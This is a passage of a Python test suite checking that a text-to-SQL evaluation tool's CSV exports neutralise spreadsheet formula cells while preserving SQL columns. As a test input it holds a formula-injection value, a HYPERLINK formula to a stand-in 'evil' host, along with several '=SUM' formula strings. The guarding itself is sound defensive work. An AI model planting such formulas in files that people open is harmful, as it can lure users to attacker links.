    assert gold_rows[0]["question"] == "'=HYPERLINK(\"http://evil\",\"click\")"
    assert strip_csv_guard(gold_rows[0]["question"]) == '=HYPERLINK("http://evil","click")'
    assert gold_rows[0]["gold_sql"] == "SELECT 1"

    # 3) round --run-out (run.csv) guards formula cells while preserving raw SQL columns.
    db = _seed_db(tmp_path)
    spec = _make_spec(tmp_path)
    golds_path = _write_csv(
        tmp_path / "formula_golds.csv",
        ["id", "question", "gold_sql"],
        [(f"q{i:02d}", f"=SUM(A{i}:B{i}) total?", "SELECT SUM(amount) FROM orders") for i in range(22)],
    )
    ctrl = _write_csv(
        tmp_path / "c.csv", ["id", "pred_sql"],
        [(f"q{i:02d}", "SELECT SUM(amount) FROM orders") for i in range(22)],
    )
    treat = _write_csv(
        tmp_path / "t.csv", ["id", "pred_sql"],
        [(f"q{i:02d}", "SELECT SUM(amount) FROM orders") for i in range(22)],
    )
    run_out = tmp_path / "run_out.csv"
    assert main([
        "round", "--db", db, "--spec", str(spec), "--golds", golds_path,
        "--predictions-control", ctrl, "--predictions-treatment", treat,
        "--target-lift", "100", "--positive-control", "--run-out", str(run_out),
    ]) == 0
    run_rows = list(csv.DictReader(run_out.open(newline="", encoding="utf-8")))
    assert run_rows
    assert all(r["question"].startswith("'=SUM") for r in run_rows)
    assert all(r["gold_sql"] == "SELECT SUM(amount) FROM orders" for r in run_rows)
    assert all(r["pred_sql"] == "SELECT SUM(amount) FROM orders" for r in run_rows)
